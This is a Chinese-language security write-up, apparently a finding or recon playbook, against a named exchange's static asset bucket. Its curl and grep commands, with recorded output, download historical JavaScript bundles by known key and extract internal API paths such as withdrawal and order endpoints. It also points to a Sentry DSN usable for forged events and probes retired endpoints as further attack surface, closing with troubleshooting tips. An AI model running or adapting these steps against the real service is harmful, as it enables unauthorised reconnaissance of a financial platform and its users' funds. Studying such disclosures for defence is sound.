# static.bitbase.com 私有桶：已知 key 匿名可读历史构建产物 → 内部接口清单 + Sentry DSN

## 0. 核心判断

对象桶（S3/CloudFront）的 **ListBucket** 权限与 **GetObject** 权限是两套东西：

- `?list-type=2` → 403 `AccessDenied`（不可列举）
- 未知 key → 403 `AccessDenied`
- **已知 key → 200，正常返回对象**

因此「桶是私有的」不等于「对象读不到」。只要 key 可推导（当前 SPA 的 script src、旧 HTML、缓存、搜索引擎），历史构建产物就能匿名下载。

## 1. 前置

- 零账号、零 Cookie、零 token，匿名 HTTPS。
- key 结构：`/assets/index-web/assets/entries/<file>`、`/assets/index-web/assets/chunks/<file>`。
- 有系统/平台代理时 `curl -k --noproxy '*'`，否则代理页会污染 200/403 判定。

## 2. 根级 config.json（线路拓扑）

```bash
curl -sS -k --noproxy '*' https://static.bitbase.com/config.json
```

实测：200，1735B JSON，含 5 条线路定义（其中 line-5 指向 API 主域）。这份文件本身就是内部环境拓扑线索。

## 3. 当前构建入口（可达性基线）

先从页面取真实 hashed 文件名：

```bash
curl -sS -k --noproxy '*' https://www.bitbase.com/ -o home.html
grep -oE '/assets/index-web/assets/[^"]+\.js' home.html | sort -u
```

再取当前入口：

```bash
curl -sS -k --noproxy '*' -o cur.js -w '%{http_code} %{size_download}\n' \
  'https://static.bitbase.com/assets/index-web/assets/entries/src_modules_index.<CURRENT_HASH>.js'
```

实测：200，715693B，`text/javascript`。

## 4. 历史构建 bundle（关键一步）

把 hash 换成旧版本的（旧 HTML / CDN 缓存 / 搜索引擎快照 / chunk 互相引用里都能找到）：

```bash
for h in DVi6RAsV CvY-2LHI; do
  curl -sS -k --noproxy '*' -o old_$h.js -w "$h %{http_code} %{size_download}\n" \
    "https://static.bitbase.com/assets/index-web/assets/entries/src_modules_index.$h.js"
done
```

实测：

| 文件 | 状态 | 大小 |
|---|---|---|
| `src_modules_index.DVi6RAsV.js` | 200 | 475563B |
| `src_modules_index.CvY-2LHI.js` | 200 | 470591B |
| 48 个旧 chunk | 全部 200 | 合计 4213728B |

这些文件**当前 SPA 已不引用**，属于历史构建残留，但仍被桶按已知 key 匿名提供。

## 5. 阴性对照（证明不是"任何路径都 200"）

```bash
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://static.bitbase.com/assets/zzq-random-7123.js'
# → 403  <?xml ...><Code>AccessDenied</Code>

curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://static.bitbase.com/?list-type=2&prefix=assets/'
# → 403（ListBucket 拒绝）

curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://static.bitbase.com/assets/index-web/assets/entries/src_modules_index.<hash>.js.map'
# → 403（sourcemap 未公开）
```

## 6. 从旧 bundle 提取接口指纹表

旧 bundle 里带一份 `{id, path, name}` 形式的事件/接口表，`name` 是中文功能名，直接给出业务语义：

```bash
grep -oE '\{id:[0-9]+,path:"[^"]+",name:"[^"]+"\}' old_*.js | sort -u | tee iface.txt
```

实测提取 34 条，例如：

| id | path | name（功能） |
|---|---|---|
| 24 | `/v4/order/order` | 单笔下单 |
| 31 | `/v4/wallet/withdraw` | 发起提现 |
| 32 | `/v4/wallet/withdraw/cancel` | 取消提现 |
| 33 | `/v4/fund/balance/transfer` | 业务账户间划转 |
| 29 | `/v4/payment/private/fiat-order` | 法币订单创建 |

同一批 bundle 里还有一枚 Sentry DSN（形如 `https://<key>@o<org>.ingest.us.sentry.io/<project>`，key 已脱敏），可用于向前端错误上报投递伪造事件（需另评估授权）。

## 7. 下线接口「仍存活」判定

拿到路径后，按线上网关前缀拼接做存活测试，并配随机路径对照：

```bash
curl -sS -k --noproxy '*' -o - -w '\n%{http_code}\n' \
  'https://<API_HOST>/acapi/v4/wallet/withdraw'
# → HTTP/2 200  {"code":401,"msg":"Token expire."}   ← 应用层响应，路由存在

curl -sS -k --noproxy '*' -o - -w '\n%{http_code}\n' \
  'https://<API_HOST>/uaapi/user/public/user/ip-limit/checkV2'
# → HTTP/2 200  {"data":{"ip":"<REDACTED>","limit":false}}   ← public 面匿名可读

curl -sS -k --noproxy '*' -o - -w '\n%{http_code}\n' \
  'https://<API_HOST>/uaapi/zzq-random-4491/path'
# → 404 Spring whitelabel   ← 对照：随机路径确实 404
```

判据：**401/200 应用层 JSON + 随机路径 404** ⇒ 该「已下线」接口仍在后端路由表，值得继续做鉴权与参数校验测试（不是直接漏洞，但是高价值攻击面）。

## 8. 失败时的常见原因

1. 只测 `?list-type=2` 见 403 就判断「桶安全」→ 最常见的误判，必须补「已知 key GET」测试。
2. 用 `.js.map`、目录遍历去撞 → 403，不能据此否定对象可读。
3. hash 写死：每次发版都变，必须从当前 HTML 重新取。
4. 走代理导致 403/空 body：用 `--noproxy '*'` 复核一次再下结论。
5. 历史 bundle 找不到：先看同目录 chunk 的互相 import、旧版 HTML 快照、搜索引擎缓存；只拿到 1 个旧 hash 也能从旧入口继续 import 出旧 chunk。